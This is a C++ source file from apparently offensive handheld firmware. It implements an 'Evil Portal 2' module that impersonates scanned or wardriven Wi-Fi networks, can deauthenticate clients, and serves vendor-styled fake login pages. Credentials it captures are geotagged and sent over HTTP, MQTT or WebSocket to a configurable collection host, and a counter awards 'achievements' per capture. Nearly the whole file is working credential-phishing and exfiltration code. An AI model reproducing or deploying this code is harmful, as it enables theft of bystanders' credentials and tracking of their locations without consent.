#include "portal2_menu.h"
#include "modules/achievements/achievements_list.h"
#include "portal2_exfil.h"
#include "portal2_geo.h"
#include "portal2_templates.h"
#include "portal2_types.h"
#include "core/display.h"
#include "core/mykeyboard.h"
#include "core/sd_functions.h"
#include "core/utils.h"
#include "evilware_paths.h"
#include "modules/wifi/evil_portal.h"
#include <ArduinoJson.h>
#include <WiFi.h>

EvilPortal2Settings portal2Settings;
Portal2LaunchContext portal2Launch;
String portal2ActiveVendor;
static Portal2GeoFix portal2LastGeo;

String portal2EnrichCsvLine(const String &csvLine) {
    if (!portal2Settings.enabled) return csvLine;
    String line = csvLine;
    if (portal2ActiveVendor.length() > 0) line += ",vendor:" + portal2ActiveVendor;
    if (portal2Settings.wardriveSession.length() > 0) line += ",session:" + portal2Settings.wardriveSession;
    if (portal2Settings.geoTag && portal2LastGeo.valid) {
        line += ",lat:" + String(portal2LastGeo.lat, 6) + ",lng:" + String(portal2LastGeo.lng, 6);
    }
    return line;
}

void portal2LoadSettings() {
    FS *fs;
    if (!getFsStorage(fs)) return;
    if (!fs->exists(EVILWARE_CONFIG_PATH)) return;

    File f = fs->open(EVILWARE_CONFIG_PATH, FILE_READ);
    if (!f) return;
    JsonDocument doc;
    if (deserializeJson(doc, f)) {
        f.close();
        return;
    }
    f.close();

    JsonObject p2 = doc["portal2"];
    if (p2.isNull()) return;

    portal2Settings.enabled = p2["enabled"] | true;
    portal2Settings.autoTemplate = p2["autoTemplate"] | true;
    portal2Settings.geoTag = p2["geoTag"] | true;
    portal2Settings.exfilEnabled = p2["exfilEnabled"] | false;
    portal2Settings.exfilMode = (Portal2ExfilMode)((int)p2["exfilMode"] | PORTAL2_EXFIL_HTTP);
    portal2Settings.exfilHost = p2["exfilHost"] | "192.168.43.1";
    portal2Settings.exfilPort = p2["exfilPort"] | 8080;
    portal2Settings.exfilTopic = p2["exfilTopic"] | "evilware/portal";
    portal2Settings.exfilPath = p2["exfilPath"] | "/capture";
    portal2Settings.wardriveSession = p2["wardriveSession"] | "";
}

void portal2SaveSettings() {
    FS *fs;
    if (!getFsStorage(fs)) return;

    JsonDocument doc;
    if (fs->exists(EVILWARE_CONFIG_PATH)) {
        File rf = fs->open(EVILWARE_CONFIG_PATH, FILE_READ);
        if (rf) {
            deserializeJson(doc, rf);
            rf.close();
        }
    }

    JsonObject p2 = doc["portal2"].to<JsonObject>();
    p2["enabled"] = portal2Settings.enabled;
    p2["autoTemplate"] = portal2Settings.autoTemplate;
    p2["geoTag"] = portal2Settings.geoTag;
    p2["exfilEnabled"] = portal2Settings.exfilEnabled;
    p2["exfilMode"] = (int)portal2Settings.exfilMode;
    p2["exfilHost"] = portal2Settings.exfilHost;
    p2["exfilPort"] = portal2Settings.exfilPort;
    p2["exfilTopic"] = portal2Settings.exfilTopic;
    p2["exfilPath"] = portal2Settings.exfilPath;
    p2["wardriveSession"] = portal2Settings.wardriveSession;

    File wf = fs->open(EVILWARE_CONFIG_PATH, FILE_WRITE);
    if (wf) {
        serializeJson(doc, wf);
        wf.close();
    }
}

void portal2OnCredential(const String &ssid, const String &vendor, const String &csvLine) {
    Portal2GeoFix geo = portal2LastGeo;
    if (portal2Settings.geoTag && !geo.valid) geo = portal2PollGeo();
    if (portal2Settings.exfilEnabled) {
        portal2ExfilCapture(ssid, vendor, csvLine, geo, portal2Settings.wardriveSession);
    }
    if (portal2ActiveVendor.length() > 0) {
        static int portal2CredCount = 0;
        portal2CredCount++;
        achievementOnPortalCapture(
            portal2CredCount, true, portal2Settings.geoTag && portal2LastGeo.valid,
            portal2Settings.exfilEnabled
        );
    }
}

static void portal2ArmLaunch(const String &ssid, uint8_t channel, bool deauth) {
    String vendorId, vendorLabel;
    String html;
    if (portal2Settings.autoTemplate) {
        html = portal2ResolveHtml(ssid, vendorId, vendorLabel);
    } else {
        vendorId = "generic";
        vendorLabel = "WiFi Login";
        html = portal2RenderTemplate(vendorId, ssid);
    }

    portal2Launch.active = true;
    portal2Launch.targetSsid = ssid;
    portal2Launch.vendorId = vendorId;
    portal2Launch.vendorLabel = vendorLabel;
    portal2Launch.htmlPage = html;
    portal2Launch.wardriveSession = portal2Settings.wardriveSession;
    portal2Launch.channel = channel;
    portal2Launch.deauth = deauth;
    portal2ActiveVendor = vendorLabel;
}

static void portal2LaunchFromWardrive() {
    if (portal2Settings.wardriveSession.length() == 0) {
        displayError("No wardrive session set", true);
        return;
    }
    String ssid;
    int ch = 6, rssi = 0;
    Portal2GeoFix geo;
    if (!portal2PickWardriveTarget(portal2Settings.wardriveSession, ssid, ch, rssi, geo)) {
        displayError("No AP in session", true);
        return;
    }
    portal2LastGeo = geo;
    displayInfo("Target: " + ssid + "\nch" + String(ch) + " " + String(rssi) + "dBm", true);
    portal2ArmLaunch(ssid, (uint8_t)ch, false);
    EvilPortal(ssid, (uint8_t)ch, false, false);
}

static void portal2LaunchFromScan() {
    displayTextLine("Scanning...");
    WiFi.scanDelete();
    const int nets = WiFi.scanNetworks(false, true);
    if (nets <= 0) {
        displayError("No networks", true);
        return;
    }

    std::vector<Option> opts;
    for (int i = 0; i < nets; i++) {
        String ssid = WiFi.SSID(i);
        if (ssid.length() == 0) ssid = WiFi.BSSIDstr(i);
        const int ch = WiFi.channel(i);
        const int rssi = WiFi.RSSI(i);
        String label = ssid + " ch" + String(ch) + " " + String(rssi);
        opts.push_back({label, [ssid, ch]() {
                            portal2ArmLaunch(ssid, (uint8_t)ch, false);
                            EvilPortal(ssid, (uint8_t)ch, false, false);
                        }});
    }
    opts.push_back({"Back", []() {}});
    addOptionToMainMenu();
    loopOptions(opts, MENU_TYPE_SUBMENU, "Portal 2 Target");
    WiFi.scanDelete();
}

void portal2SettingsMenu() {
    portal2LoadSettings();
    while (true) {
        std::vector<Option> opts = {
            {String("Enabled: ") + (portal2Settings.enabled ? "ON" : "OFF"),
             []() {
                 portal2Settings.enabled = !portal2Settings.enabled;
                 portal2SaveSettings();
             }},
            {String("Auto template: ") + (portal2Settings.autoTemplate ? "ON" : "OFF"),
             []() {
                 portal2Settings.autoTemplate = !portal2Settings.autoTemplate;
                 portal2SaveSettings();
             }},
            {String("Geo tag: ") + (portal2Settings.geoTag ? "ON" : "OFF"),
             []() {
                 portal2Settings.geoTag = !portal2Settings.geoTag;
                 portal2SaveSettings();
             }},
            {String("Exfil: ") + (portal2Settings.exfilEnabled ? "ON" : "OFF"),
             []() {
                 portal2Settings.exfilEnabled = !portal2Settings.exfilEnabled;
                 portal2SaveSettings();
             }},
            {"Exfil mode: HTTP",  []() { portal2Settings.exfilMode = PORTAL2_EXFIL_HTTP; portal2SaveSettings(); }},
            {"Exfil mode: MQTT",  []() { portal2Settings.exfilMode = PORTAL2_EXFIL_MQTT; portal2SaveSettings(); }},
            {"Exfil mode: WS",    []() { portal2Settings.exfilMode = PORTAL2_EXFIL_WS; portal2SaveSettings(); }},
            {"Set exfil host",    []() {
                 portal2Settings.exfilHost = keyboard(portal2Settings.exfilHost, 40, "Phone IP:");
                 portal2SaveSettings();
             }},
            {"Set exfil port",    []() {
                 String p = keyboard(String(portal2Settings.exfilPort), 6, "Port:");
                 portal2Settings.exfilPort = p.toInt();
                 if (portal2Settings.exfilPort == 0) portal2Settings.exfilPort = 8080;
                 portal2SaveSettings();
             }},
            {"Wardrive session",  []() {
                 FS *fs;
                 if (!getFsStorage(fs)) return;
                 evilwareEnsureDir(*fs, EVILWARE_DIR_WARDRIVING);
                 String picked = loopSD(*fs, true, "CSV", EVILWARE_DIR_WARDRIVING);
                 if (picked.length() > 0) {
                     portal2Settings.wardriveSession = picked.substring(picked.lastIndexOf('/') + 1);
                     portal2SaveSettings();
                 }
             }},
            {"Seed templates",    []() {
                 FS *fs;
                 if (getFsStorage(fs)) {
                     portal2SeedDefaultTemplates(*fs);
                     displayInfo("Templates saved to SD", true);
                 }
             }},
            {"Back",              []() {}},
        };
        const int sel = loopOptions(opts, MENU_TYPE_SUBMENU, PORTAL2_MODEL_NAME);
        if (sel == -1 || sel == (int)opts.size() - 1) return;
    }
}

void EvilPortal2(String ssid, uint8_t channel, bool deauth) {
    portal2LoadSettings();
    if (!portal2Settings.enabled) {
        EvilPortal(ssid, channel, deauth, false);
        return;
    }

    if (ssid.length() > 0) {
        portal2ArmLaunch(ssid, channel, deauth);
        EvilPortal(ssid, channel, deauth, false);
        return;
    }

    std::vector<Option> opts = {
        {"From wardrive session", portal2LaunchFromWardrive},
        {"Pick scanned AP",       portal2LaunchFromScan},
        {"Custom SSID",           []() {
             String custom = keyboard("Free Wifi", 32, "Portal SSID:");
             if (custom == "\x1B") custom = "Free Wifi";
             portal2ArmLaunch(custom, 6, false);
             EvilPortal(custom, 6, false, false);
         }},
        {"Settings",              portal2SettingsMenu},
        {"Back",                  []() {}},
    };
    addOptionToMainMenu();
    const int sel = loopOptions(opts, MENU_TYPE_SUBMENU, PORTAL2_MODEL_NAME);
    (void)sel;
}
